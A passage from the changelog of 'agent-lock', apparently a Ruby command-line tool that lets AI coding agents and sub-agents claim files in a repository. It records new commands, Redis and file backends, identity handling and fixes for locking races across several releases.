- `alock skills install --help` names every skill it installs, and renders at all: an empty example string used to crash dry-cli-help, and the launcher exited 0 with no output.
- Development moves to Ruby 4.1.0-preview1 (`.ruby-version`). CI runs the suite on both 4.0.6 and 4.1.0-preview1, and rubocop on whatever `.ruby-version` names. `required_ruby_version` is unchanged.
- Development and test gems are grouped in the `Gemfile`.
- The spec suite uses a local Redis when one answers, even if `REDIS_URL` is set.

## [2.1.0] - 2026-09-30

### Added

- Help screens come from `dry-cli-help`: `alock -h` now opens with the gem's title and a description of what it does and how the two backends are chosen, lists commands in registration order, and wraps everything at 85 columns. The hand-written backend banner that used to print above dry-cli's own help is gone.

### Changed

- Finding a Redis now cascades: `REDIS_URL` is tried first when it is set, then `redis://127.0.0.1:6379/0`, and only when neither answers does a virgin tree default to the file store. Previously `REDIS_URL` replaced the local default rather than preceding it, so a shared Redis being down sent the tree straight to the filesystem even with one running locally. `RedisStore.url` now reports the URL that actually answered.

## [0.2.0]

### Added

- An `agent-lock` skill, shipped in the gem under `skills/`, that teaches an agent to claim files: naming itself on every call, running `alock` in the checkout it writes, and claiming its own files inside an orchestrator's lock. `alock skill install [--into DIR] [--force]` copies it into a skills directory, and `alock skill path` prints where the bundled copy is. `--for claude` installs into `~/.claude/skills`; without `--for` or `--into`, `~/.agents/skills` is the default for most other agents.
- `AGENT_LOCK_MUTEX_TIMEOUT`, the seconds a claim waits for the store's mutex.
- `whoami`, which prints the name this session signs locks with, its parent, and where each came from.
- A virgin tree now defaults to the Redis backend when one answers on `REDIS_URL`, and the file store when none does, rather than always defaulting to file. `AGENT_LOCK_BACKEND` still overrides it, and a tree that already has a backend recorded stays on it regardless of what Redis is doing. Two processes racing to decide the default for the same virgin tree are made to agree: the marker recording the choice is claimed with `O_CREAT|O_EXCL`, and every process builds from whichever value actually lands on disk rather than its own guess. See `README.md#backends`.
- Colorized `--help` and error output via `pastel`, disabled automatically when stdout is not a terminal.
- `AGENT_LOCK_TEST_BACKEND`, which runs the whole spec suite against Redis instead of the file store. CI now runs the suite once per backend.

### Changed

- The packaged gem no longer includes `.plans/`.
- `redis` and `pastel` are now runtime dependencies of the gem, rather than gems you install yourself to opt into the Redis backend: deciding the default now means probing for Redis whether or not you asked for it.
- A sub-agent that sets `AGENT_ID` but not `AGENT_PARENT_ID` takes its session's own name as its parent: `CLAUDE_SESSION_ID` if set, else the fingerprint. Claude Code runs sub-agents inside the parent's own process, so without this every sub-agent signed locks as the parent and none could block another.
- Ownership no longer runs upwards. `mine`, `release`, `release-all` and `note` cover your own locks and your sub-agents', never your parent's, so a sub-agent finishing up no longer releases the orchestrator's claim.
- A sub-agent asking for exactly its parent's scope is refused with exit 1 and told to claim something narrower.
- A scope that is empty, or that resolves outside the tree, is refused with exit 2. An empty scope used to mean the whole tree, and `/etc/passwd` used to become a lock on the tree-local file `passwd`. Absolute paths inside the tree, globs included, are made relative.
- `list` counts only live locks as held, lists interrupted ones separately, and tags a live lock past the stale window `STALE`, as do `check` and `mine`. `--json` carries `stale`.
- Hints and error messages name the program that was run, `alock` or `agent-lock`.
- `whoami` without `AGENT_ID` warns that every sub-agent of the session shares that name.

### Fixed

- A sub-agent claiming inside its parent's lock was told `ALREADY YOURS` and nothing was recorded, so two siblings could both claim the same file. The sub-agent now gets a lock of its own, which blocks its siblings.
- Claims on overlapping scopes with different names raced: the conflict scan and the write were separate steps, and `O_EXCL` or `SET NX` only guard an identical scope. Ten parallel claims of `lib/**` and `lib/aN.rb` left up to eleven overlapping locks. Every claim now scans and writes under one store-wide mutex: `flock` on the file store, a leased `SET NX PX` key released by compare-and-delete on Redis.
- Holding one file and asking for a wider scope answered `ALREADY YOURS` and wrote nothing, so the rest of the wider scope stayed open. Only a lock that contains the requested scope counts as already yours now.
- A live holder's lock was reaped once it was older than the stale window, measured from when it was taken, so an agent working for more than two hours lost its lock while still writing. A lock on this machine is now cleared only when its holder has exited; one from another machine expires when untouched past the window, and `note` counts as a touch.
- The `resume` and `break` hints printed before the listing they belong to whenever stdout and stderr went down one pipe, which is how an agent harness reads them. Stdout is flushed before a hint is written.
- A scope starting with a dot, such as `.plans/**` or `.github/**`, produced a lock file whose name also started with one, and the file store's `Dir.glob` skipped it. The lock was written and then enumerated nowhere, so `list`, `mine` and `check` reported it absent and a second session was free to acquire an overlapping scope. Both agents were told they held it.

## [0.1.0]

First release.

- `acquire`, `release`, `check`, `list`, `mine`, `release-all`, `break`, plus `note` and `resume` for work a crash interrupted.
- Session identity: `AGENT_ID`, else `CLAUDE_SESSION_ID`, else a fingerprint of the first ancestor process that is not a shell, so a lock survives the fresh shell an agent harness starts for every command.
- Locks live in `.git/agent-locks`, one store per repository, shared by every worktree and untrackable by git.
- Glob scopes, and a conflict rule that refuses rather than guesses.
- Sub-agents work inside a parent's claim; siblings block each other.
- Stale locks are reaped by liveness, and orphaned rather than deleted when they carry notes.
- Optional Redis backend, chosen explicitly and recorded per tree.
- Optional `--enforce` freeze via `chflags uchg` on macOS.

[#17]: https://github.com/kigster/agent-lock/issues/17
[#19]: https://github.com/kigster/agent-lock/issues/19
[#21]: https://github.com/kigster/agent-lock/issues/21
[#23]: https://github.com/kigster/agent-lock/issues/23
[#25]: https://github.com/kigster/agent-lock/issues/25
[#27]: https://github.com/kigster/agent-lock/issues/27
[#28]: https://github.com/kigster/agent-lock/issues/28
[#30]: https://github.com/kigster/agent-lock/issues/30
[#31]: https://github.com/kigster/agent-lock/issues/31
[#32]: https://github.com/kigster/agent-lock/issues/32
[#44]: https://github.com/kigster/agent-lock/issues/44
[#46]: https://github.com/kigster/agent-lock/issues/46
[#49]: https://github.com/kigster/agent-lock/issues/49
[#50]: https://github.com/kigster/agent-lock/issues/50
[#51]: https://github.com/kigster/agent-lock/issues/51
[#52]: https://github.com/kigster/agent-lock/issues/52
[#53]: https://github.com/kigster/agent-lock/issues/53
[#54]: https://github.com/kigster/agent-lock/issues/54
[#55]: https://github.com/kigster/agent-lock/issues/55
[#56]: https://github.com/kigster/agent-lock/issues/56
[#58]: https://github.com/kigster/agent-lock/issues/58
[#59]: https://github.com/kigster/agent-lock/issues/59
[#60]: https://github.com/kigster/agent-lock/issues/60
[#61]: https://github.com/kigster/agent-lock/issues/61
[#62]: https://github.com/kigster/agent-lock/issues/62
[#63]: https://github.com/kigster/agent-lock/issues/63
[#64]: https://github.com/kigster/agent-lock/issues/64
[#68]: https://github.com/kigster/agent-lock/issues/68
[#70]: https://github.com/kigster/agent-lock/issues/70
[#76]: https://github.com/kigster/agent-lock/issues/76
[#79]: https://github.com/kigster/agent-lock/issues/79
[#82]: https://github.com/kigster/agent-lock/issues/82
[#83]: https://github.com/kigster/agent-lock/issues/83
[#84]: https://github.com/kigster/agent-lock/issues/84
[#85]: https://github.com/kigster/agent-lock/issues/85
[#86]: https://github.com/kigster/agent-lock/issues/86
[#87]: https://github.com/kigster/agent-lock/issues/87
[#88]: https://github.com/kigster/agent-lock/issues/88
[#89]: https://github.com/kigster/agent-lock/issues/89
[#90]: https://github.com/kigster/agent-lock/issues/90
[#92]: https://github.com/kigster/agent-lock/pull/92
[#93]: https://github.com/kigster/agent-lock/issues/93
[#94]: https://github.com/kigster/agent-lock/pull/94
[#95]: https://github.com/kigster/agent-lock/pull/95
[#97]: https://github.com/kigster/agent-lock/issues/97
[#98]: https://github.com/kigster/agent-lock/pull/98
[#99]: https://github.com/kigster/agent-lock/issues/99
[#100]: https://github.com/kigster/agent-lock/issues/100
[#101]: https://github.com/kigster/agent-lock/pull/101
[#102]: https://github.com/kigster/agent-lock/issues/102
[#103]: https://github.com/kigster/agent-lock/pull/103
[#107]: https://github.com/kigster/agent-lock/pull/107
[#108]: https://github.com/kigster/agent-lock/pull/108
[#109]: https://github.com/kigster/agent-lock/pull/109
[2.1.0]: https://github.com/kigster/agent-lock/compare/v2.0.1...v2.1.0
[3.0.0]: https://github.com/kigster/agent-lock/compare/v2.1.0...v3.0.0
[3.1.0]: https://github.com/kigster/agent-lock/compare/v3.0.0...v3.1.0
[4.0.0]: https://github.com/kigster/agent-lock/compare/v3.1.0...v4.0.0
[5.0.0]: https://github.com/kigster/agent-lock/compare/v4.0.0...v5.0.0
[5.0.1]: https://github.com/kigster/agent-lock/compare/v5.0.0...v5.0.1
[unreleased]: https://github.com/kigster/agent-lock/compare/v5.0.1...HEAD
